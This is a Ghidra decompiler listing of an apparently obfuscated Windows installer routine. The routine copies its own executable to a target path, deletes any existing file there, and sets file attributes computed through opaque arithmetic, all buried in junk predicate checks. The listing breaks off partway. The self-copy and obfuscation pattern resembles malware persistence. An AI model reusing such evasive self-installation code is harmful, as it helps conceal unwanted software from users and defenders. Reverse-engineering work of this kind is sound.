/*
 * agent/installer.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 3   range: 0x14009af70 - 0x1400a1d10
 */

/* ---- installer_main @ 0x14009af70 ---- */
undefined4 installer_main(LPCWSTR param_1)

{
  uint uVar1;
  uint uVar2;
  DWORD DVar3;
  BOOL BVar4;
  int iVar5;
  ulonglong uVar6;
  uint uVar7;
  ulonglong uVar8;
  ulonglong uVar9;
  ulonglong uVar10;
  ulonglong uVar11;
  ulonglong uVar12;
  ulonglong uVar13;
  uint uVar14;
  ulonglong uVar15;
  ulonglong uVar16;
  uint uVar17;
  uint uVar18;
  ulonglong uVar19;
  ulonglong uVar20;
  ulonglong uVar21;
  uint uVar22;
  uint uVar23;
  ulonglong uVar24;
  uint uVar25;
  ulonglong uVar26;
  bool bVar27;
  undefined1 local_649;
  undefined4 local_648;
  uint local_644;
  int local_640;
  undefined1 local_639;
  undefined1 local_638;
  undefined1 local_634;
  undefined1 local_630;
  undefined1 local_62c;
  undefined1 local_628;
  undefined1 local_624;
  undefined1 local_620;
  undefined1 local_61c;
  undefined1 local_618;
  undefined1 local_614;
  undefined1 local_610;
  undefined1 local_60c;
  undefined1 local_608;
  undefined1 local_604;
  undefined1 local_600;
  undefined1 local_5fc;
  undefined1 local_5f8;
  undefined1 local_5f4;
  undefined1 local_5e8;
  undefined1 local_5e4;
  undefined1 local_5e0;
  undefined1 local_5dc;
  undefined1 local_5d8;
  undefined1 local_5d4;
  undefined1 local_5d0;
  undefined1 local_5cc;
  undefined1 local_5c8;
  undefined1 local_5c4;
  undefined1 local_5c0;
  undefined1 local_5bc;
  undefined1 local_5b0;
  undefined1 local_5ac;
  undefined1 local_5a8;
  undefined1 local_5a4;
  undefined1 local_5a0;
  undefined1 local_59c;
  undefined1 local_598;
  undefined1 local_594;
  undefined1 local_590;
  undefined1 local_58c;
  undefined1 local_588;
  undefined1 local_584;
  undefined1 local_580;
  undefined1 local_57c;
  undefined1 local_578;
  undefined1 local_574;
  undefined1 local_570;
  undefined1 local_56c;
  undefined1 local_568;
  undefined1 local_564;
  undefined1 local_560;
  undefined1 local_55c;
  undefined1 local_550;
  undefined1 local_54c;
  undefined1 local_548;
  undefined1 local_544;
  undefined1 local_540;
  undefined1 local_53c;
  undefined1 local_538;
  undefined1 local_534;
  undefined1 local_530;
  undefined1 local_52c;
  undefined1 local_528;
  undefined1 local_524;
  undefined1 local_520;
  undefined1 local_51c;
  undefined1 local_518;
  undefined1 local_514;
  undefined1 local_510;
  undefined1 local_50c;
  undefined1 local_4f8;
  undefined1 local_4f4;
  undefined1 local_4f0;
  undefined1 local_4ec;
  undefined1 local_4e8;
  undefined1 local_4e4;
  undefined1 local_4e0;
  undefined1 local_4dc;
  undefined1 local_4d8;
  undefined1 local_4d4;
  undefined1 local_4d0;
  undefined1 local_4cc;
  undefined1 local_4c8;
  undefined1 local_4c4;
  undefined1 local_4c0;
  undefined1 local_4bc;
  undefined1 local_4b8;
  undefined1 local_4b4;
  undefined1 local_4b0;
  undefined1 local_4ac;
  undefined1 local_4a8;
  undefined1 local_4a4;
  undefined1 local_4a0;
  undefined1 local_49c;
  undefined1 local_498;
  undefined1 local_494;
  undefined1 local_490;
  undefined1 local_48c;
  undefined1 local_488;
  undefined1 local_484;
  undefined1 local_480;
  undefined1 local_47c;
  undefined1 local_478;
  undefined1 local_474;
  undefined1 local_470;
  undefined1 local_46c;
  undefined1 local_468;
  undefined1 local_464;
  undefined1 local_460;
  undefined1 local_45c;
  undefined1 local_458;
  undefined1 local_454;
  undefined1 local_450;
  undefined1 local_44c;
  undefined1 local_448;
  undefined1 local_444;
  undefined1 local_440;
  undefined1 local_43c;
  undefined1 local_438;
  undefined1 local_434;
  undefined1 local_430;
  undefined1 local_42c;
  undefined1 local_428;
  undefined1 local_424;
  undefined1 local_420;
  undefined1 local_41c;
  undefined1 local_418;
  undefined1 local_414;
  undefined1 local_410;
  undefined1 local_40c;
  undefined1 local_408;
  undefined1 local_404;
  undefined1 local_400;
  undefined1 local_3fc;
  undefined1 local_3f8;
  undefined1 local_3f4;
  undefined1 local_3f0;
  undefined1 local_3ec;
  undefined1 local_3e8;
  undefined1 local_3e4;
  undefined1 local_3e0;
  undefined1 local_3dc;
  undefined1 local_3d8;
  undefined1 local_3d4;
  undefined1 local_3d0;
  undefined1 local_3cc;
  undefined1 local_3c8;
  undefined1 local_3c4;
  undefined1 local_3c0;
  undefined1 local_3bc;
  undefined1 local_3b8;
  undefined1 local_3b4;
  undefined1 local_3b0;
  undefined1 local_3ac;
  undefined1 local_3a8;
  undefined1 local_3a4;
  undefined1 local_3a0;
  undefined1 local_39c;
  undefined1 local_398;
  undefined1 local_394;
  undefined1 local_390;
  undefined1 local_38c;
  undefined1 local_388;
  undefined1 local_384;
  undefined1 local_380;
  undefined1 local_37c;
  undefined1 local_378;
  undefined1 local_374;
  undefined1 local_370;
  undefined1 local_36c;
  undefined1 local_368;
  undefined1 local_364;
  undefined1 local_360;
  undefined1 local_35c;
  undefined1 local_358;
  undefined1 local_354;
  undefined1 local_350;
  undefined1 local_34c;
  undefined1 local_348;
  undefined1 local_344;
  undefined1 local_340;
  undefined1 local_33c;
  undefined1 local_338;
  undefined1 local_334;
  undefined1 local_330;
  undefined1 local_32c;
  undefined1 local_328;
  undefined1 local_324;
  undefined1 local_320;
  undefined1 local_31c;
  undefined1 local_318;
  undefined1 local_314;
  LPCWSTR local_300;
  DWORD local_2f8;
  DWORD local_2f4;
  ulonglong local_2f0;
  ulonglong local_2e8;
  BOOL local_2dc;
  _PROCESS_INFORMATION *local_2d8;
  _PROCESS_INFORMATION *local_2d0;
  undefined8 local_2c8;
  _STARTUPINFOW *local_2c0;
  _STARTUPINFOW *local_2b8;
  undefined8 local_2b0;
  _PROCESS_INFORMATION local_2a8;
  _STARTUPINFOW local_290;
  WCHAR local_228 [264];
  
  local_644 = (uint)&local_649 ^ 0x8851b663;
  uVar1 = (uint)&local_649 ^ 0x3bae513b;
  local_648 = 0xb74442cb;
  local_640 = -0x76809d97;
  if (param_1 != (LPCWSTR)0x0) {
    uVar2 = uVar1 ^ (uint)&local_649 ^ 0x64c71144;
    local_638 = ((uVar2 * -0x1f2bd380 ^ uVar2 * 0x71c1a859 >> 0xd) >> 0xc & 1) == 0;
    if (!(bool)local_638) {
      uVar2 = 0;
      do {
        uVar2 = uVar2 + 1;
      } while (uVar2 < ((uint)&local_649 & 3) + 1);
      local_634 = 0;
    }
    uVar2 = uVar1 ^ (uint)&local_649 ^ 0x49daeeb;
    uVar7 = uVar2 + 0xecf52912;
    local_630 = (uVar7 + (uVar2 ^ uVar7) * -0x130ad6ed >> 7 & 1) == 0;
    if (!(bool)local_630) {
      uVar2 = 0;
      do {
        uVar2 = uVar2 + 1;
      } while (uVar2 < ((uint)&local_649 & 3) + 1);
      local_62c = 0;
    }
    uVar2 = uVar1 ^ (uint)&local_649 ^ 0x4572df5f;
    local_628 = ((uVar2 * 0x1e85f580 ^ uVar2 * -0x49c2f415 >> 0xd) >> 7 & 1) == 0;
    if (!(bool)local_628) {
      uVar2 = 0;
      do {
        uVar2 = uVar2 + 1;
      } while (uVar2 < ((uint)&local_649 & 3) + 1);
      local_624 = 0;
    }
    if (*param_1 != L'\0') {
      uVar2 = uVar1 ^ (uint)&local_649 ^ 0x347efe41;
      uVar7 = uVar2 + 0x688b14d3;
      local_620 = (uVar7 + (uVar2 ^ uVar7) * 0x688b14d3 >> 2 & 1) == 0;
      if (!(bool)local_620) {
        uVar2 = 0;
        do {
          uVar2 = uVar2 + 1;
        } while (uVar2 < ((uint)&local_649 & 3) + 1);
        local_61c = 0;
      }
      local_300 = param_1;
      local_2f4 = GetModuleFileNameW((HMODULE)0x0,local_228,0x104);
      local_618 = (((uVar1 ^ (uint)&local_649) + 0x28cf3c9e ^ 0x27a7c505) * 0xf68f99b >> 0x1c & 1)
                  == 0;
      if (!(bool)local_618) {
        uVar2 = 0;
        do {
          uVar2 = uVar2 + 1;
        } while (uVar2 < ((uint)&local_649 & 3) + 1);
        local_614 = 0;
      }
      local_610 = -1 < (int)(((uVar1 ^ (uint)&local_649) + 0x150f876c ^ 0xad143c2b) * -0x47e444b9);
      if (!(bool)local_610) {
        uVar2 = 0;
        do {
          uVar2 = uVar2 + 1;
        } while (uVar2 < ((uint)&local_649 & 3) + 1);
        local_60c = 0;
      }
      uVar2 = uVar1 ^ (uint)&local_649 ^ 0x20670729;
      uVar7 = uVar2 + 0x14a1322b;
      local_608 = (uVar7 + (uVar2 ^ uVar7) * 0x14a1322b >> 3 & 1) == 0;
      if (!(bool)local_608) {
        uVar2 = 0;
        do {
          uVar2 = uVar2 + 1;
        } while (uVar2 < ((uint)&local_649 & 3) + 1);
        local_604 = 0;
      }
      if (local_2f4 != 0) {
        local_600 = (((uVar1 ^ (uint)&local_649) + 0xb52d4170 ^ 0xc5fa2f91) * 0x70d76ee1 >> 0x15 & 1
                    ) == 0;
        if (!(bool)local_600) {
          uVar2 = 0;
          do {
            uVar2 = uVar2 + 1;
          } while (uVar2 < ((uint)&local_649 & 3) + 1);
          local_5fc = 0;
        }
        uVar2 = uVar1 ^ (uint)&local_649 ^ 0x7b5d8e62;
        uVar7 = uVar2 + 0x54d439a1;
        local_5f8 = (uVar7 + (uVar2 ^ uVar7) * 0x54d439a1 >> 0x17 & 1) == 0;
        if (!(bool)local_5f8) {
          uVar2 = 0;
          do {
            uVar2 = uVar2 + 1;
          } while (uVar2 < ((uint)&local_649 & 3) + 1);
          local_5f4 = 0;
        }
        if (local_2f4 < 0x104) {
          local_5e8 = ((uVar1 ^ (uint)&local_649 ^ 0x14866303) * 0x136faa80 >> 0x1a & 1) == 0;
          if (!(bool)local_5e8) {
            uVar2 = 0;
            do {
              uVar2 = uVar2 + 1;
            } while (uVar2 < ((uint)&local_649 & 3) + 1);
            local_5e4 = 0;
          }
          uVar2 = uVar1 ^ (uint)&local_649 ^ 0xd1d233e5;
          uVar7 = uVar2 + 0x79e605bc;
          local_5e0 = (uVar7 + (uVar2 ^ uVar7) * 0x79e605bd >> 0x1e & 1) == 0;
          if (!(bool)local_5e0) {
            uVar2 = 0;
            do {
              uVar2 = uVar2 + 1;
            } while (uVar2 < ((uint)&local_649 & 3) + 1);
            local_5dc = 0;
          }
          local_5d8 = ((uVar1 ^ (uint)&local_649 ^ 0x63b564d2) * 0x42245c80 >> 0x19 & 1) == 0;
          if (!(bool)local_5d8) {
            uVar2 = 0;
            do {
              uVar2 = uVar2 + 1;
            } while (uVar2 < ((uint)&local_649 & 3) + 1);
            local_5d4 = 0;
          }
          uVar2 = uVar1 ^ (uint)&local_649 ^ 0xa1034883;
          local_5d0 = ((uVar2 * -0x19c7d380 ^ uVar2 * -0x26338fa7 >> 0xd) >> 9 & 1) == 0;
          if (!(bool)local_5d0) {
            uVar2 = 0;
            do {
              uVar2 = uVar2 + 1;
            } while (uVar2 < ((uint)&local_649 & 3) + 1);
            local_5cc = 0;
          }
          uVar2 = uVar1 ^ (uint)&local_649 ^ 0xf625c79;
          uVar7 = uVar2 + 0xd67a06;
          local_5c8 = (uVar7 + (uVar2 ^ uVar7) * 0xd67a07 >> 0xe & 1) == 0;
          if (!(bool)local_5c8) {
            uVar2 = 0;
            do {
              uVar2 = uVar2 + 1;
            } while (uVar2 < ((uint)&local_649 & 3) + 1);
            local_5c4 = 0;
          }
          iVar5 = CompareStringOrdinal(local_228,-1,local_300,-1,1);
          local_5c0 = (((uVar1 ^ (uint)&local_649) + 0x72318a43 ^ 0x3901dd2b) * 0x4b305769 >> 0x17 &
                      1) == 0;
          if (!(bool)local_5c0) {
            uVar2 = 0;
            do {
              uVar2 = uVar2 + 1;
            } while (uVar2 < ((uint)&local_649 & 3) + 1);
            local_5bc = 0;
          }
          if (iVar5 == 2) {
            uVar2 = uVar1 ^ (uint)&local_649 ^ 0x2d77cfb9;
            uVar7 = uVar2 + 0x9f3d3275;
            if ((uVar7 + (uVar2 ^ uVar7) * -0x60c2cd8b >> 0x17 & 1) != 0) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
            }
            local_639 = 0;
          }
          else {
            uVar2 = uVar1 ^ (uint)&local_649 ^ 0xe1c39124;
            local_5b0 = ((uVar2 * 0x2c94c680 ^ uVar2 * 0x5859298d >> 0xd) >> 10 & 1) == 0;
            if (!(bool)local_5b0) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
              local_5ac = 0;
            }
            uVar2 = uVar1 ^ (uint)&local_649 ^ 0x79a53697;
            local_5a8 = ((uVar2 * 0x2b94d780 ^ uVar2 * -0x1da8d651 >> 0xd) >> 10 & 1) == 0;
            if (!(bool)local_5a8) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
              local_5a4 = 0;
            }
            DVar3 = GetFileAttributesW(local_300);
            local_5a0 = (((uVar1 ^ (uint)&local_649) + 0x501c1445 ^ 0x35b64935) * 0x65aa5d71 >> 0x1d
                        & 1) == 0;
            if (!(bool)local_5a0) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
              local_59c = 0;
            }
            if (DVar3 != 0xffffffff) {
              local_598 = (((uVar1 ^ (uint)&local_649) + 0xbd49646 ^ 0x238eb039) * 0x285a267f >>
                           0x1b & 1) == 0;
              if (!(bool)local_598) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_594 = 0;
              }
              local_590 = (((uVar1 ^ (uint)&local_649) + 0xca67a34 ^ 0x1fd98b01) * -0x765800 >> 0xd
                          & 1) == 0;
              if (!(bool)local_590) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_58c = 0;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0xc32f587f;
              uVar7 = uVar2 + 0x76eea34c;
              local_588 = (uVar7 + (uVar2 ^ uVar7) * 0x76eea34d >> 0x12 & 1) == 0;
              if (!(bool)local_588) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_584 = 0;
              }
              SetFileAttributesW(local_300,0x80);
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0xb2a68c1c;
              local_580 = ((uVar2 * 0x1027ad80 ^ uVar2 * 0x4a204f5b >> 0xd) >> 7 & 1) == 0;
              if (!(bool)local_580) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_57c = 0;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x11943ef7;
              local_578 = ((uVar2 * -0x404f7e80 ^ uVar2 * 0x777f6103 >> 0xd) >> 0xf & 1) == 0;
              if (!(bool)local_578) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_574 = 0;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x1acbf3b5;
              uVar7 = uVar2 + 0x97d8959a;
              local_570 = (uVar7 + (uVar2 ^ uVar7) * -0x68276a65 >> 0x10 & 1) == 0;
              if (!(bool)local_570) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_56c = 0;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x42f81e84;
              uVar7 = uVar2 + 0x783fc1cd;
              local_568 = (uVar7 + (uVar2 ^ uVar7) * 0x783fc1cd >> 0xf & 1) == 0;
              if (!(bool)local_568) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_564 = 0;
              }
              BVar4 = DeleteFileW(local_300);
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x8dce2d9c;
              local_560 = ((uVar2 * -0x172d7180 ^ uVar2 * 0x23d1a51d >> 0xd) >> 7 & 1) == 0;
              if (!(bool)local_560) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_55c = 0;
              }
              if (BVar4 == 0) {
                if (((uVar1 ^ (uint)&local_649 ^ 0x1a8ac6e4) * 0x7cf76780 >> 0x1b & 1) != 0) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                }
                local_639 = 0;
                goto LAB_1400a1b4c;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x56a50d75;
              local_550 = ((uVar2 * 0x1fbe6d80 ^ uVar2 * -0x4dc08325 >> 0xd) >> 0xf & 1) == 0;
              if (!(bool)local_550) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_54c = 0;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x5a0ae6d8;
              uVar7 = uVar2 + 0x25d388e9;
              local_548 = (uVar7 + (uVar2 ^ uVar7) * 0x25d388e9 >> 5 & 1) == 0;
              if (!(bool)local_548) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_544 = 0;
              }
            }
            local_540 = (((uVar1 ^ (uint)&local_649) + 0x6117fa3f ^ 0xf7444d9c) * -0x6242e800 >>
                         0x1e & 1) == 0;
            if (!(bool)local_540) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
              local_53c = 0;
            }
            uVar2 = uVar1 ^ (uint)&local_649 ^ 0x83f44;
            uVar7 = uVar2 + 0x5798d095;
            local_538 = (uVar7 + (uVar2 ^ uVar7) * 0x5798d095 >> 4 & 1) == 0;
            if (!(bool)local_538) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
              local_534 = 0;
            }
            local_530 = (((uVar1 ^ (uint)&local_649) + 0xec64fa76 ^ 0x5bf721e) * -0x16247797 >> 0x1c
                        & 1) == 0;
            if (!(bool)local_530) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
              local_52c = 0;
            }
            fs_create_dirs(local_300);
            uVar2 = uVar1 ^ (uint)&local_649 ^ 0x59e0785;
            local_528 = ((uVar2 * 0x5b19a980 ^ uVar2 * 0x22b63353 >> 0xd) >> 0xb & 1) == 0;
            if (!(bool)local_528) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
              local_524 = 0;
            }
            uVar2 = uVar1 ^ (uint)&local_649 ^ 0x525d3930;
            uVar7 = uVar2 + 0xd1764722;
            local_520 = (uVar7 + (uVar2 ^ uVar7) * -0x2e89b8dd >> 0x1d & 1) == 0;
            if (!(bool)local_520) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
              local_51c = 0;
            }
            uVar2 = uVar1 ^ (uint)&local_649 ^ 0xa8338fe1;
            uVar7 = uVar2 + 0x1dc8ee9d;
            local_518 = (uVar7 + (uVar2 ^ uVar7) * 0x1dc8ee9d >> 3 & 1) == 0;
            if (!(bool)local_518) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
              local_514 = 0;
            }
            uVar2 = uVar1 ^ (uint)&local_649 ^ 0x7302f1c7;
            local_510 = ((uVar2 * -0x665ee480 ^ uVar2 * 0x63334237 >> 0xd) >> 0x10 & 1) == 0;
            if (!(bool)local_510) {
              uVar2 = 0;
              do {
                uVar2 = uVar2 + 1;
              } while (uVar2 < ((uint)&local_649 & 3) + 1);
              local_50c = 0;
            }
            BVar4 = CopyFileW(local_228,local_300,1);
            if (BVar4 == 0) {
              if (((uVar1 ^ (uint)&local_649 ^ 0x1a58cd21) * 0x6cdaeded >> 0xf & 1) != 0) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
              }
              if (((uVar1 ^ (uint)&local_649 ^ 0x80eecc5) * -0x3c61c40f >> 0xd & 1) != 0) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
              }
              local_639 = 0;
            }
            else {
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0xdb327f18;
              local_4f8 = ((uVar2 * 0xce19d80 ^ uVar2 * -0x7de63cc5 >> 0xd) >> 0xe & 1) == 0;
              if (!(bool)local_4f8) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_4f4 = 0;
              }
              local_4f0 = (((uVar1 ^ (uint)&local_649) + 0x431d3bd4 ^ 0xdd74150c) * -0x6196d127 >>
                           0x1c & 1) == 0;
              if (!(bool)local_4f0) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_4ec = 0;
              }
              local_4e8 = (((uVar1 ^ (uint)&local_649) + 0x6ecbc36f ^ 0x44231258) * 0x2ae8d137 >>
                           0x1d & 1) == 0;
              if (!(bool)local_4e8) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_4e4 = 0;
              }
              local_2f8 = GetFileAttributesW(local_300);
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x27e9642c;
              uVar7 = uVar2 + 0x1743c80a;
              local_4e0 = (uVar7 + (uVar2 ^ uVar7) * 0x1743c80b >> 2 & 1) == 0;
              if (!(bool)local_4e0) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_4dc = 0;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x86e8079e;
              uVar7 = uVar2 + 0xaa698f57;
              local_4d8 = (uVar7 + (uVar2 ^ uVar7) * -0x559670a9 >> 10 & 1) == 0;
              if (!(bool)local_4d8) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_4d4 = 0;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x1d85f366;
              local_4d0 = ((uVar2 * -0x1f6ab680 ^ uVar2 * 0x25c12a93 >> 0xd) >> 0xc & 1) == 0;
              if (!(bool)local_4d0) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_4cc = 0;
              }
              local_4c8 = (((uVar1 ^ (uint)&local_649) + 0x7e0045bd ^ 0x532cb49f) * 0x67891800 >>
                           0x10 & 1) == 0;
              if (!(bool)local_4c8) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_4c4 = 0;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x924edd8f;
              uVar7 = uVar2 + 0x5f3d86ba;
              local_4c0 = (uVar7 + (uVar2 ^ uVar7) * 0x5f3d86bb >> 0x19 & 1) == 0;
              if (!(bool)local_4c0) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_4bc = 0;
              }
              if (local_2f8 != 0xffffffff) {
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x5d9b4957;
                uVar7 = uVar2 + 0x176cbd14;
                local_4b8 = (uVar7 + (uVar2 ^ uVar7) * 0x176cbd15 >> 0x12 & 1) == 0;
                if (!(bool)local_4b8) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_4b4 = 0;
                }
                local_4b0 = (((uVar1 ^ (uint)&local_649) + 0xedf3d6ae ^ 0xe5c6b1ad) * -0x54c7e800 >>
                             0xe & 1) == 0;
                if (!(bool)local_4b0) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_4ac = 0;
                }
                local_4a8 = ((uVar1 ^ (uint)&local_649 ^ 0x983e48) * 0x6e2aab7 >> 0x13 & 1) == 0;
                if (!(bool)local_4a8) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_4a4 = 0;
                }
                uVar2 = (uint)&local_649 ^ 0x63e27d3f;
                uVar7 = (uint)&local_649 ^ 0x9c1d82c0;
                uVar14 = ((local_640 + 0x9eee1481U ^ 0xffffffff) & uVar2 |
                         local_640 + 0x9eee1481U & uVar7) ^
                         ((local_640 + 0x9eee1481U ^ 0xffffffff) & uVar2 |
                         local_640 + 0x9eee1481U & uVar7);
                uVar2 = (uint)&local_649 ^ 0xffd7539a;
                uVar2 = uVar2 ^ (uVar2 & 0x9fb0fc2e | ((uint)&local_649 ^ 0x28ac65) & 0x604f03d1);
                uVar7 = (local_640 + 0x6448abe7U ^ 0xffffffff) & local_640 + 0x6448abe7U |
                        local_640 + 0x6448abe7U & (local_640 + 0x6448abe7U ^ 0xffffffff);
                uVar17 = uVar1 ^ (uint)&local_649 ^ 0x1b4e2481;
                uVar22 = uVar17 + 0x1565ea73;
                local_4a0 = (uVar22 + (uVar17 ^ uVar22) * 0x1565ea73 >> 3 & 1) == 0;
                if (!(bool)local_4a0) {
                  uVar17 = 0;
                  do {
                    uVar17 = uVar17 + 1;
                  } while (uVar17 < ((uint)&local_649 & 3) + 1);
                  local_49c = 0;
                }
                uVar22 = (-(0x4cb373df - local_640) ^ 0xffffffffU) & local_640 + 0xb34c8c21U |
                         -(0x4cb373df - local_640) & (local_640 + 0xb34c8c21U ^ 0xffffffff);
                uVar18 = (uint)&local_649 ^ 0xace9ac31;
                uVar23 = (uint)&local_649 ^ 0x531653ce;
                uVar25 = uVar1 ^ (uint)&local_649 ^ 0x19048fa2;
                uVar17 = uVar25 + 0xd087a8bf;
                local_498 = (uVar17 + (uVar25 ^ uVar17) * -0x2f785741 >> 0xb & 1) == 0;
                if (!(bool)local_498) {
                  uVar17 = 0;
                  do {
                    uVar17 = uVar17 + 1;
                  } while (uVar17 < ((uint)&local_649 & 3) + 1);
                  local_494 = 0;
                }
                uVar25 = uVar1 ^ (uint)&local_649 ^ 0x713b8fd8;
                uVar17 = uVar25 + 0x3224871b;
                local_490 = (uVar17 + (uVar25 ^ uVar17) * 0x3224871b >> 0x13 & 1) == 0;
                if (!(bool)local_490) {
                  uVar17 = 0;
                  do {
                    uVar17 = uVar17 + 1;
                  } while (uVar17 < ((uint)&local_649 & 3) + 1);
                  local_48c = 0;
                }
                uVar17 = ((uVar22 ^ 0xffffffff) & uVar18 | uVar22 & uVar23) ^
                         (uVar18 & 0x15299f6 | uVar23 & 0xfead6609);
                uVar22 = uVar1 ^ (uint)&local_649 ^ 0xde18b707;
                uVar18 = uVar22 + 0x5b35a77;
                local_488 = (uVar18 + (uVar22 ^ uVar18) * 0x5b35a77 >> 6 & 1) == 0;
                if (!(bool)local_488) {
                  uVar22 = 0;
                  do {
                    uVar22 = uVar22 + 1;
                  } while (uVar22 < ((uint)&local_649 & 3) + 1);
                  local_484 = 0;
                }
                local_480 = ((uVar1 ^ (uint)&local_649 ^ 0x6e79173b) * -0x1269f780 >> 0x16 & 1) == 0
                ;
                if (!(bool)local_480) {
                  uVar22 = 0;
                  do {
                    uVar22 = uVar22 + 1;
                  } while (uVar22 < ((uint)&local_649 & 3) + 1);
                  local_47c = 0;
                }
                uVar18 = (uint)&local_649 ^ 0x8fb1071b;
                uVar22 = (uint)&local_649 ^ 0x704ef8e4;
                uVar18 = ((local_640 - 0xf3f01bU ^ 0xffffffff) & uVar18 |
                         local_640 - 0xf3f01bU & uVar22) ^
                         ((-(0xf3f01b - local_640) ^ 0xffffffffU) & uVar18 |
                         -(0xf3f01b - local_640) & uVar22);
                uVar22 = -(-0x5d82f98a - uVar18);
                local_2f8 = -(-(((uVar22 ^ uVar18 ^ 0xffffffff) & uVar22) -
                               (-((uVar17 ^ 0xffffffff) & 0xfead6609 | uVar17 & 0x15299f6) -
                               (((uVar2 & 0x604f03d1 | uVar2 ^ 0x604f03d1) -
                                (((uVar2 ^ 0xffffffff | 0x9fb0fc2e) ^ 0xffffffff) &
                                ((uint)&local_649 ^ 0xbd988f10 | (uint)&local_649 ^ 0x426770ef))) +
                               ((uVar7 ^ uVar7 + 0xbe3193cf ^ 0xffffffff) & uVar7)))) -
                             (((((local_2f8 ^ 0xffffffff | 0xfffffff9) ^ 0xffffffff) &
                               ((uint)&local_649 ^ 0x36bc49f5 | (uint)&local_649 ^ 0xc943b60a)) +
                              ((local_2f8 ^ 0xffffffff) & 6 | local_2f8 & 0xfffffff9)) -
                             (uVar14 & uVar14 << 2 | uVar14 ^ uVar14 << 2)));
                SetFileAttributesW(local_300,local_2f8);
              }
              local_478 = ((uVar1 ^ (uint)&local_649 ^ 0x74a6eca8) * -0x55c2f2a3 >> 0x13 & 1) == 0;
              if (!(bool)local_478) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
